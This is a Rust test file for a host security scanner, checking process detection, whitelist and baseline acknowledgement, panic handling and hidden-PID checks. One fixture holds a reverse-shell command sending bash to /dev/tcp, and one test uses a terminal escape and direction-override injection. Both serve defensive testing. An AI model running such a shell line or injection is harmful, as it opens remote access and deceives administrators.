        write(root, &format!("/proc/{pid}/status"), &format!("Name:\t{name}\nPPid:\t1\nUid:\t1000 1000 1000 1000\n"));
        write(root, &format!("/proc/{pid}/cmdline"), name);
        symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
    }

    #[test]
    fn a_file_name_that_says_pid_is_not_a_process() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        process(root, 1, "/usr/bin/init");
        put(root, "/home/anna/Downloads/PID 1 x/run.sh", b"#!/bin/bash\nbash -i >& /dev/tcp/1.2.3.4/4 0>&1\n", 0o755);
        let report = scan(root, &[ModuleId::FsPerms, ModuleId::ProcAudit], None);
        let found = report.findings.iter().find(|f| f.rule == "FS-SCRIPT-SUSPICIOUS").expect("the script");
        assert!(!found.evidence.contains("context: PID 1 PPID"), "taken for process 1: {}", found.evidence);
        assert!(found.evidence.contains("context: "), "its own context (the file's time): {}", found.evidence);
    }

    #[test]
    fn a_file_named_like_a_packaged_one_with_a_bracket_is_not_the_packaged_one() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/var/lib/dpkg/status", "Package: iputils-ping\nStatus: install ok installed\n");
        write(root, "/var/lib/dpkg/info/iputils-ping.list", "/usr/bin/ping\n");
        put(root, "/usr/bin/ping", b"ping as shipped", 0o755);
        // a SUID file with a name that starts like the packaged one
        put(root, "/usr/bin/ping (evil", b"not the package's", 0o4755);
        let report = scan(root, &[ModuleId::FsPerms], None);
        let found = report
            .findings
            .iter()
            .find(|f| f.rule.starts_with("FS-SUID") && f.title.contains("/usr/bin/ping (evil"))
            .expect("the SUID file");
        assert!(!found.evidence.contains("package: iputils-ping"), "{}", found.evidence);
    }

    #[test]
    fn a_hidden_copy_that_is_the_eleventh_file_of_its_folder_is_still_found() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        // the program that runs, and a hidden copy of it that sorts last among twelve
        put(root, "/home/anna/Downloads/prog", &elf(1), 0o755);
        process(root, 800, "/home/anna/Downloads/prog");
        for n in 0..11u8 {
            put(root, &format!("/tmp/.h/a{n:02}"), &elf(10 + n), 0o755);
        }
        put(root, "/tmp/.h/z-copy", &elf(1), 0o755);
        let report = scan(root, &[ModuleId::FsPerms, ModuleId::ProcAudit, ModuleId::NetProc], None);
        let linked = report.findings.iter().find(|f| f.rule == "CORR-SAME-PROGRAM").expect("linked to its hidden copy");
        assert!(linked.evidence.contains("/tmp/.h/z-copy"), "{}", linked.evidence);
    }

    #[test]
    fn context_is_not_read_out_of_evidence_text_again() {
        let source = |path: &str| fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join(path)).expect("source");
        let context = source("src/context.rs");
        for forbidden in ["fn pid_in", "fn file_in", "pid_in(", "file_in(", "split(\"PID \")"] {
            assert!(!context.contains(forbidden), "src/context.rs reads evidence text again: {forbidden}");
        }
        let correlate = source("src/modules/correlate/mod.rs");
        let from = correlate.find("fn hidden_copies").expect("hidden_copies");
        let body = &correlate[from..correlate[from..].find("\n}\n").map_or(correlate.len(), |n| from + n)];
        assert!(!body.contains(".evidence"), "hidden_copies reads evidence text again");
    }
}

// ------------------------------------------------------------------ TASK-10

mod acknowledging {
    use super::*;
    use scanner::helper::{handle, parse_request, watched_for, Mode, Places, Request};
    use scanner::watch::{check, record};

    fn places(dir: &Path) -> Places {
        Places {
            root: SysRoot::new(dir.join("root")),
            whitelist: dir.join("etc/scanner/whitelist.toml"),
            baselines: dir.join("var/lib/scanner"),
            reports: dir.join("var/log/scanner"),
            last_scan: dir.join("var/lib/scanner/last-scan.json"),
            lock_dir: dir.join("run/scanner"),
            journal: false,
        }
    }

    /// A night after which both the whitelist and the baseline were changed by hand.
    fn both_changed(dir: &Path) -> (Places, scanner::watch::Watched) {
        let places = places(dir);
        fs::create_dir_all(places.whitelist.parent().expect("folder")).expect("mkdir");
        fs::write(&places.whitelist, Config::default().to_toml().expect("toml")).expect("write");
        fs::create_dir_all(&places.baselines).expect("mkdir");
        fs::write(places.automatic_baseline(), "{}").expect("baseline");
        let w = watched_for(&places);
        let (_, snapshot) = check(&w);
        record(&w, &snapshot, None).expect("record");
        let text = fs::read_to_string(&places.whitelist).expect("read");
        fs::write(&places.whitelist, text.replace("ignore_rules = []", "ignore_rules = [\"NET-REVSHELL\"]"))
            .expect("hand");
        fs::write(places.automatic_baseline(), "{\"changed\":true}").expect("hand");
        (places, w)
    }

    fn shown(w: &scanner::watch::Watched, rule: &str) -> scanner::finding::Finding {
        check(w).0.into_iter().find(|f| f.rule == rule).unwrap_or_else(|| panic!("{rule} is shown"))
    }

    fn ask(places: &Places, f: &scanner::finding::Finding) -> scanner::helper::Reply {
        let request = Request::AcknowledgeWatch { rule: f.rule.clone(), sha256: f.sha256.clone().expect("a hash") };
        handle(&request, Mode::Change, Some(1001), places)
    }

    #[test]
    fn only_the_file_that_was_shown_is_acknowledged() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = both_changed(dir.path());
        let list = shown(&w, "CFG-WHITELIST-CHANGED");
        assert!(ask(&places, &list).ok);
        let (left, _) = check(&w);
        let rules: Vec<&str> = left.iter().map(|f| f.rule.as_str()).collect();
        assert!(!rules.contains(&"CFG-WHITELIST-CHANGED"), "{rules:?}");
        assert!(rules.contains(&"CFG-BASELINE-CHANGED"), "the other one still alarms: {rules:?}");
    }

    #[test]
    fn a_file_that_changed_after_it_was_shown_is_not_acknowledged() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (places, w) = both_changed(dir.path());
        let baseline = shown(&w, "CFG-BASELINE-CHANGED");
        // it changes once more before the administrator says yes
        fs::write(places.automatic_baseline(), "{\"changed\":\"again\"}").expect("again");
        let reply = ask(&places, &baseline);
        assert!(!reply.ok, "{reply:?}");
        assert!(reply.error.as_deref().is_some_and(|e| e.contains("scan again")), "{reply:?}");
        let (left, _) = check(&w);
        assert!(left.iter().any(|f| f.rule == "CFG-BASELINE-CHANGED"), "nothing was written");
    }

    #[test]
    fn a_request_without_what_was_shown_or_for_another_rule_is_refused() {
        assert!(parse_request(br#"{"request":"acknowledge-watch"}"#).is_err());
        assert!(parse_request(br#"{"request":"acknowledge-watch","rule":"CFG-WHITELIST-CHANGED"}"#).is_err());
        let sha = "a".repeat(64);
        assert!(parse_request(
            format!(r#"{{"request":"acknowledge-watch","rule":"NET-REVSHELL","sha256":"{sha}"}}"#).as_bytes()
        )
        .is_err());
        assert!(parse_request(
            br#"{"request":"acknowledge-watch","rule":"CFG-BASELINE-CHANGED","sha256":"not a hash"}"#
        )
        .is_err());
        assert!(parse_request(
            format!(r#"{{"request":"acknowledge-watch","rule":"CFG-BASELINE-CHANGED","sha256":"{sha}"}}"#).as_bytes()
        )
        .is_ok());
    }

    #[test]
    fn the_findings_carry_the_hash_of_the_file_they_showed() {
        let dir = tempfile::Builder::new().tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let (_, w) = both_changed(dir.path());
        for rule in ["CFG-WHITELIST-CHANGED", "CFG-BASELINE-CHANGED"] {
            let hash = shown(&w, rule).sha256.expect("a hash");
            assert_eq!(hash.len(), 64, "{rule}");
        }
    }
}

// ------------------------------------------------------------------ TASK-11

mod a_step_that_panics {
    use super::*;
    use scanner::finding::Finding;
    use scanner::modules::Collector;
    use scanner::report::Report;
    use scanner::scan::{guarded_step, no_baseline_after_failed_steps};

    #[test]
    fn leaves_the_findings_that_were_there_and_makes_the_report_incomplete() {
        let mut col = Collector::default();
        col.push(Finding::new(Severity::Medium, "fs_perms", "FS-HOME-HIDDEN-PROGRAM", "found before"));
        let mut failed = Vec::new();
        // a step that adds a finding and then goes wrong
        guarded_step("the correlation of findings", &mut col, &mut failed, |col| {
            col.push(Finding::new(Severity::Critical, "correlate", "CORR-SAME-PROGRAM", "half made"));
            panic!("a made-up bug in a step");
        });
        assert_eq!(failed, ["the correlation of findings"]);
        let titles: Vec<&str> = col.findings.iter().map(|f| f.title.as_str()).collect();
        assert_eq!(titles, ["found before"], "what was there stays, what the step half made goes");
        assert!(col.gaps.iter().any(|g| g.contains("the correlation of findings")), "{:?}", col.gaps);

        // the report says the scan was not complete, and its exit code is 3 when nothing serious was found
        let mut report = Report { failed_steps: failed.clone(), ..Report::default() };
        report.finalize();
        assert!(report.incomplete().is_some_and(|why| why.contains("the correlation of findings")));
        assert_eq!(report.exit_code(), 3);
        // and no automatic baseline is saved or updated from it
        assert!(no_baseline_after_failed_steps(&report).is_some_and(|why| why.contains("not saved")));
        assert!(no_baseline_after_failed_steps(&Report::default()).is_none());
    }

    #[test]
    fn a_step_that_goes_well_changes_nothing_in_the_way() {
        let mut col = Collector::default();
        let mut failed = Vec::new();
        guarded_step("context", &mut col, &mut failed, |col| {
            col.push(Finding::new(Severity::Low, "fs_perms", "FS-DOWNLOAD-PROGRAM", "made by the step"));
        });
        assert!(failed.is_empty());
        assert_eq!(col.findings.len(), 1);
        // a normal scan has no failed steps, in the report either
        let report = scan(tempfile::tempdir().expect("tempdir").path(), &[ModuleId::Persistence], None);
        assert!(report.failed_steps.is_empty());
        assert!(!report.to_json().expect("json").contains("failed_steps"));
    }
}

// ------------------------------------------------------------------ BESLUT-B

mod saving_a_baseline_by_hand {
    use super::*;
    use scanner::watch::{acknowledge, acknowledge_baseline, hold_baseline, pending_changes, record, Watched};

    fn changed(dir: &Path) -> Watched {
        let w = Watched {
            whitelist: dir.join("whitelist.toml"),
            whitelist_copy: dir.join("state/whitelist-last-night.toml"),
            baseline: dir.join("state/baseline.json"),
            baseline_record: dir.join("state/baseline-last-night.sha256"),
            guard: |_| None,
        };
        fs::create_dir_all(dir.join("state")).expect("mkdir");
        fs::write(&w.whitelist, "ignore_rules = []\n").expect("write");
        fs::write(&w.baseline, "{}").expect("write");
        let (_, snapshot) = scanner::watch::check(&w);
        record(&w, &snapshot, None).expect("record");
        fs::write(&w.whitelist, "ignore_rules = [\"NET-REVSHELL\"]\n").expect("whitelist by hand");
        fs::write(&w.baseline, "{\"changed\":1}").expect("baseline by hand");
        w
    }

    fn rules(w: &Watched) -> Vec<String> {
        scanner::watch::check(w).0.into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn a_baseline_saved_by_hand_acknowledges_only_the_baseline() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        acknowledge_baseline(&w).expect("acknowledged");
        let left = rules(&w);
        assert!(!left.contains(&"CFG-BASELINE-CHANGED".to_string()), "{left:?}");
        assert!(left.contains(&"CFG-WHITELIST-CHANGED".to_string()), "the whitelist change still alarms: {left:?}");
    }

    #[test]
    fn acknowledge_watch_says_what_it_approves_before_it_does() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        let said = pending_changes(&w).join("\n");
        assert!(said.contains("whitelist") && said.contains("NET-REVSHELL"), "{said}");
        assert!(said.contains("baseline"), "{said}");
        acknowledge(&w).expect("acknowledged");
        assert!(pending_changes(&w).is_empty());
    }

    fn ask(w: &Watched, input: &str, terminal: bool, yes: bool) -> (scanner::watch::Acknowledged, String) {
        let mut out = Vec::new();
        let result =
            scanner::watch::acknowledge_asked(w, &mut input.as_bytes(), &mut out, terminal, yes).expect("asked");
        (result, String::from_utf8(out).expect("text"))
    }

    #[test]
    fn acknowledge_watch_shows_the_changes_asks_and_acknowledges_on_a_yes() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        let (result, said) = ask(&w, "y\n", true, false);
        assert_eq!(result, scanner::watch::Acknowledged::Done);
        assert!(said.contains("NET-REVSHELL") && said.contains("[y/N]"), "{said}");
        assert!(rules(&w).is_empty(), "both are acknowledged");
    }

    #[test]
    fn acknowledge_watch_changes_nothing_on_a_no_or_an_empty_answer() {
        for answer in ["n\n", "\n", ""] {
            let dir = tempfile::tempdir().expect("tempdir");
            let w = changed(dir.path());
            let (result, said) = ask(&w, answer, true, false);
            assert_eq!(result, scanner::watch::Acknowledged::Declined, "{answer:?}");
            assert!(said.contains("Nothing was changed"), "{said}");
            assert_eq!(rules(&w).len(), 2, "still alarms: {answer:?}");
        }
    }

    #[test]
    fn acknowledge_watch_changes_nothing_without_a_terminal_unless_yes_is_given() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        // even a "y" on a pipe is not an answer from a person
        let (result, said) = ask(&w, "y\n", false, false);
        assert_eq!(result, scanner::watch::Acknowledged::Declined);
        assert!(said.contains("no terminal"), "{said}");
        assert_eq!(rules(&w).len(), 2);
        // --yes approves what the same run printed
        let (result, said) = ask(&w, "", false, true);
        assert_eq!(result, scanner::watch::Acknowledged::Done);
        assert!(said.contains("NET-REVSHELL"), "what is approved is printed first: {said}");
        assert!(rules(&w).is_empty());
    }

    #[test]
    fn a_file_that_changes_after_it_was_shown_is_not_acknowledged() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        // the person answers after the files were swapped: the input is read when asked
        struct Swap<'a>(&'a Watched, bool);
        impl std::io::Read for Swap<'_> {
            fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
                if !self.1 {
                    self.1 = true;
                    fs::write(&self.0.whitelist, "ignore_rules = [\"ALL-OF-THEM\"]\n").expect("swap");
                    buf[..2].copy_from_slice(b"y\n");
                    return Ok(2);
                }
                Ok(0)
            }
        }
        let mut input = std::io::BufReader::new(Swap(&w, false));
        let mut out = Vec::new();
        let result = scanner::watch::acknowledge_asked(&w, &mut input, &mut out, true, false);
        assert!(result.is_err(), "{result:?}");
        let left = rules(&w);
        assert!(left.contains(&"CFG-WHITELIST-CHANGED".to_string()), "the swapped file still alarms: {left:?}");
    }

    #[test]
    fn nothing_pending_changes_nothing() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        acknowledge(&w).expect("acknowledged");
        let (result, said) = ask(&w, "y\n", true, false);
        assert_eq!(result, scanner::watch::Acknowledged::NothingPending);
        assert!(said.contains("nothing to acknowledge"), "{said}");
    }

    #[test]
    fn what_acknowledge_watch_prints_has_its_control_and_direction_characters_written_out() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        // a real entry, and one made to wipe the lines above it and to reverse what follows
        fs::write(&w.whitelist, "ignore_rules = [\"NET-REVSHELL\", \"\\u001b[3A\\u001b[2K\\r all is well \\u202e\"]\n")
            .expect("whitelist");
        let (_, said) = ask(&w, "n\n", true, false);
        assert!(said.contains("NET-REVSHELL"), "{said}");
        for bad in ['\u{1b}', '\r', '\u{202e}'] {
            assert!(!said.contains(bad), "{bad:?} reached the terminal as it is: {said:?}");
        }
        // they are shown, so the person sees what is hidden
        assert!(said.contains("all is well"), "{said}");
        assert!(said.lines().count() >= 4, "no line was lost: {said}");
        // the same for the list the other function makes
        let listed = pending_changes(&w).join("\n");
        assert!(!listed.contains('\u{1b}') && !listed.contains('\u{202e}'), "{listed:?}");
    }

    #[test]
    fn the_hold_says_what_clears_it() {
        let dir = tempfile::tempdir().expect("tempdir");
        let w = changed(dir.path());
        let why = hold_baseline(&scanner::watch::check(&w).0).expect("held");
        assert!(why.contains("--acknowledge-watch"), "{why}");
        assert!(why.contains("only the baseline"), "saving a baseline does not clear the whitelist: {why}");
    }
}

// ------------------------------------------------------------------ the system whitelist must be readable

mod files_everyone_reads {
    use super::*;
    use scanner::config_update::{update_file, Update};

    fn mode(path: &Path) -> u32 {
        fs::metadata(path).expect("meta").permissions().mode() & 0o777
    }

    #[test]
    fn a_whitelist_made_or_updated_by_the_package_can_be_read_by_everyone() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("etc/scanner/whitelist.toml");
        // created by the package: the window and every scan of an ordinary user read it
        assert!(matches!(update_file(&path).expect("created"), Update::Created));
        assert_eq!(mode(&path) & 0o044, 0o044, "the whitelist is {:o}, and a user cannot read it", mode(&path));
        assert_eq!(mode(&path.with_extension("defaults.json")) & 0o044, 0o044, "the record of defaults too");
        // updated: the new text and the copy of the old one
        fs::write(&path, "allowed_listen_ports = [\"tcp/22\"]\n").expect("write");
        fs::set_permissions(&path, fs::Permissions::from_mode(0o644)).expect("chmod");
        let _ = fs::remove_file(path.with_extension("defaults.json"));
        assert!(matches!(update_file(&path).expect("updated"), Update::Added { .. }));
        assert_eq!(mode(&path) & 0o044, 0o044);
        assert_eq!(mode(&path.with_extension("toml.bak")) & 0o044, 0o044, "the copy of the old file");
    }

    #[test]
    fn a_report_is_still_the_owners_alone() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("report.json");
        scanner::saving::save(&path, b"{}").expect("saved");
        assert_eq!(mode(&path), 0o600);
        let public = dir.path().join("readable.toml");
        scanner::saving::save_readable(&public, b"x = 1\n").expect("saved");
        assert_eq!(mode(&public) & 0o044, 0o044);
    }
}

mod a_whitelist_left_unreadable_by_an_earlier_version {
    use super::*;
    use scanner::config_update::update_file;

    #[test]
    fn is_made_readable_again_by_the_next_update() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("whitelist.toml");
        let text = Config::default().to_toml().expect("toml");
        fs::write(&path, text).expect("write");
        let record = path.with_extension("defaults.json");
        scanner::config_update::write_record(&path).expect("record");
        for p in [&path, &record] {
            fs::set_permissions(p, fs::Permissions::from_mode(0o600)).expect("chmod");
        }
        update_file(&path).expect("updated");
        for p in [&path, &record] {
            let mode = fs::metadata(p).expect("meta").permissions().mode() & 0o777;
            assert_eq!(mode & 0o044, 0o044, "{} is {mode:o}", p.display());
        }
    }
}

// ------------------------------------------------------------------ F5 and F11: the deep check for hidden PIDs

mod deep_pid_check {
    use super::*;

    #[test]
    fn the_deep_check_asks_proc_about_every_number_and_not_kill_first() {
        // a rootkit that hides a process from the listing and from kill(2) must not pass: the kernel's
        // "no such process" is not taken as an answer (docs/module-map.md, "Known ways around the checks")
        let source = fs::read_to_string("src/modules/net_proc/hidden.rs").expect("source");
        assert!(!source.contains("test_kill_process") && !source.contains("rustix::process::kill"));
        let docs = fs::read_to_string("docs/module-map.md").expect("docs");
        assert!(docs.contains("does not ask `kill(pid, 0)` first"));
    }

    use scanner::modules::net_proc::find_hidden_deep;
    use scanner::modules::{Collector, ScanCtx};
    use std::collections::{BTreeSet, HashSet};

    fn stat(pid: u32, started: u64) -> String {
        format!("{pid} (x) S 1 1 1 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 {started}\n")
    }

    fn proc_with(root: &Path, pid: u32, tgid: u32, started: u64) {
        write(root, &format!("/proc/{pid}/status"), &format!("Name:\tx\nTgid:\t{tgid}\nPPid:\t1\n"));
        write(root, &format!("/proc/{pid}/stat"), &stat(pid, started));
    }

    fn found(root: &Path, between: &dyn Fn(u32)) -> BTreeSet<u32> {
        let (cfg, sys) = (Config::default(), SysRoot::new(root));
        let ctx = ScanCtx {
            sys: &sys,
            cfg: &cfg,
            deep_pid_scan: true,
            wallet_watch_secs: 0,
            privileged: true,
            processes: &[],
            accounts: Vec::new(),
        };
        let _ = Collector::default();
        // the listing never shows the pid: that is what hiding it means
        let list = || HashSet::new();
        find_hidden_deep(&ctx, &HashSet::new(), &BTreeSet::new(), 900, &list, between)
    }

    #[test]
    fn a_process_that_ends_during_the_check_is_not_reported() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        proc_with(root, 777, 777, 100);
        let gone = |pid: u32| {
            if pid == 777 {
                fs::remove_dir_all(root.join("proc/777")).expect("the process ends");
            }
        };
        assert!(found(root, &gone).is_empty());
    }

    #[test]
    fn a_pid_that_another_process_took_during_the_check_is_not_reported() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        proc_with(root, 777, 777, 100);
        // the same number, another process: it started later
        let reused = |pid: u32| {
            if pid == 777 {
                fs::write(root.join("proc/777/stat"), stat(777, 99_999)).expect("reused");
            }
        };
        assert!(found(root, &reused).is_empty());
    }

    #[test]
    fn a_process_that_is_really_hidden_is_still_found_and_a_thread_is_not() {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        proc_with(root, 777, 777, 100);
        // a thread of process 1: not a process of its own
        proc_with(root, 778, 1, 100);
        assert_eq!(found(root, &|_| {}), BTreeSet::from([777]));
    }
}

mod a_step_that_goes_wrong_without_a_copy {
    use super::*;
    use scanner::finding::Finding;
    use scanner::modules::Collector;
    use scanner::scan::guarded_step;

    fn found(title: &str) -> Finding {
        Finding::new(Severity::Low, "fs_perms", "FS-DOWNLOAD-PROGRAM", title)
    }

    #[test]
    fn cuts_off_what_it_added_and_says_so_when_it_also_took_findings_away() {
        let mut col = Collector::default();
        for i in 0..5 {
            col.push(found(&format!("before {i}")));
        }
        let mut failed = Vec::new();
        // added two and panicked: cut off, nothing else said
        guarded_step("linking", &mut col, &mut failed, |col| {
            col.push(found("added 1"));
            col.push(found("added 2"));
            panic!("a made-up bug");
        });
        assert_eq!(col.findings.len(), 5);
        assert!(col.gaps.last().is_some_and(|g| !g.contains("taken away")), "{:?}", col.gaps);
        // took one away and panicked: it cannot be put back, and says so
        guarded_step("context", &mut col, &mut failed, |col| {
            col.findings.pop();
            panic!("a made-up bug");
        });
        assert_eq!(col.findings.len(), 4);
        assert!(col.gaps.last().is_some_and(|g| g.contains("taken away")), "{:?}", col.gaps);
        assert_eq!(failed, ["linking", "context"]);
    }
}
